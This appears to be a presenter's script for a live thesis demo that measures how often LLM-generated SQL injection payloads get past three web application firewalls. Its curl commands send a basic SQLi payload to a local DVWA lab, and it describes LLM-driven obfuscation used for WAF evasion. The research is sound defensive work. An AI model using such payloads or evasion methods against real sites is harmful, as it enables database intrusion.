# Live Demo Script — WAF vs LLM-Generated Payloads

**Total time: 4–6 minutes.** Run this *after* the slides, when you say "I have a short live demo."
The goal is to show the pipeline working end-to-end on ONE payload, then show the headline
numbers coming out of the real database — not to run a full 3-hour experiment live.

> ⏱ **Before the talk:** do everything in "Pre-flight" so the demo is instant and can't fail live.
> Keep a terminal open in the project root: `cd waf-llm-pipeline && source venv/bin/activate`

---

## 0. Pre-flight (do this BEFORE the presentation, not live)

```bash
cd waf-llm-pipeline
source venv/bin/activate
docker ps                       # confirm CRS :8080, SafeLine :8082, open-appsec :8083, DVWA :4280 are up
ollama list                     # confirm the six models are present
python -c "import sqlite3;print('db ok', sqlite3.connect('results/data_final.db').execute('select count(*) from results').fetchone())"
```

Have these three things ready in separate terminal tabs so you can switch instantly:
- **Tab A** — the pipeline (for the one-payload live run)
- **Tab B** — a raw `curl` showing WAF block vs bypass
- **Tab C** — the metrics output / figures folder

---

## 1. Show the two-path idea with a single payload  (~90 sec)

**Say:** "Here's the core idea — the same payload sent two ways. First straight to DVWA with no WAF."

```bash
# Oracle path — no WAF. A working SQLi returns data.
curl -s "http://127.0.0.1:4280/vulnerabilities/sqli/?id=1'+OR+'1'='1&Submit=Submit" \
  --cookie "security=low; PHPSESSID=<your-session>" | grep -i "First name" | head
```

**Say:** "It returns user rows — so this payload is a *real exploit*. Now the same payload through
the rule-based WAF."

```bash
# WAF path — CRS. Same payload, expect 403 Forbidden.
curl -s -o /dev/null -w "CRS says: %{http_code}\n" \
  "http://127.0.0.1:8080/vulnerabilities/sqli/?id=1'+OR+'1'='1&Submit=Submit" \
  --cookie "security=low; PHPSESSID=<your-session>"
```

**Say:** "403 — blocked. That's the dual-path oracle: it's only a *bypass* if it's a real exploit
AND the WAF let it through. Now the same payload against the ML WAF."

```bash
curl -s -o /dev/null -w "open-appsec says: %{http_code}\n" \
  "http://127.0.0.1:8083/vulnerabilities/sqli/?id=1'+OR+'1'='1&Submit=Submit" \
  --cookie "security=low; PHPSESSID=<your-session>"
```

**Say:** "200 — it went straight through. One payload, three different verdicts. That difference
is the whole thesis."

---

## 2. Run one short generation + test cycle  (~2 min)

**Say:** "Now let's watch the LLM actually generate obfuscated payloads and test them live —
just one small cycle."

```bash
# One iteration, one run, into a throwaway DB so the real results aren't touched.
python run_repeated.py --config config.yaml --repeats 1 --iterations 1
```

**While it runs, narrate:**
- "It's prompting the local models, per attack category, for obfuscated payloads."
- "Each one is sent through the WAF path and the no-WAF oracle."
- "The classifier labels each: detected, bypassed, or unblocked-non-exploit."
- "Everything is logged to SQLite — and from the second iteration, the model would see its own
   failures as feedback."

**Say (when it finishes):** "That's one cycle. The full study is six runs of two iterations —
3,449 payloads per WAF."

---

## 3. Show a real bypass payload the LLM invented  (~45 sec)

**Say:** "Here's an actual obfuscated payload the LLM generated that bypassed the semantic WAF."

```bash
python inspect_outcome.py --db results/data_final.db --outcome bypassed --waf safeline --limit 3
```

**Say:** "Notice the obfuscation — comment injection, case changes, encoding — but it still
executes. And it appears in *no* public wordlist; overlap was under 1%."

---

## 4. Show the headline numbers straight from the data  (~60 sec)

**Say:** "And here are the results generated directly from that database — no hand-editing."

```bash
# Regenerate the objective-1 table live (fast, reads the DB)
python metrics_objectives.py --db results/data_final.db --baseline-db results/baseline.db
cat results/figures/objective1/objective1_rates.md
```

**Say:** "There it is — CRS 0.1%, SafeLine 15.8%, open-appsec 65.9%, each with its 95% Wilson
confidence interval. Every number in my thesis comes straight out of this pipeline."

*(Optional — open the figure if a viewer is handy:)*
```bash
open results/figures/objective1/fig_bypass_by_waf.png        # macOS
# xdg-open on Linux
```

---

## 5. Close  (~15 sec)

**Say:** "So in a few minutes you've seen the whole loop: generate, test through the WAF and the
oracle, classify, and report — reproducible from a clean environment with the configuration
manual. Happy to take questions."

---

## Fallback plan (if something fails live)

| If this fails... | Do this |
|---|---|
| A container is down | Skip the live curl; show pre-captured screenshots of the three verdicts. |
| The generation cycle stalls / is slow | Ctrl-C, say "in the interest of time here's a completed run," jump to Step 4. |
| Ollama is slow to respond | Have a pre-recorded 20-sec screen capture of one cycle ready to play. |
| Any DB error | You already ran Step 4's command in pre-flight — show the saved `objective1_rates.md`. |

**Golden rule:** never debug live. If a step misbehaves, move to the pre-captured version and
keep talking. The numbers are already computed and saved — the live run is illustrative, not
load-bearing.

---

## Quick command reference (print this)

```
docker ps                                    # containers up?
ollama list                                  # models present?
curl ... :4280 ...                           # oracle path (no WAF)
curl ... :8080 ... / :8082 / :8083           # WAF paths
python run_repeated.py --repeats 1 --iterations 1
python inspect_outcome.py --db results/data_final.db --outcome bypassed --waf safeline --limit 3
python metrics_objectives.py --db results/data_final.db --baseline-db results/baseline.db
cat results/figures/objective1/objective1_rates.md
```
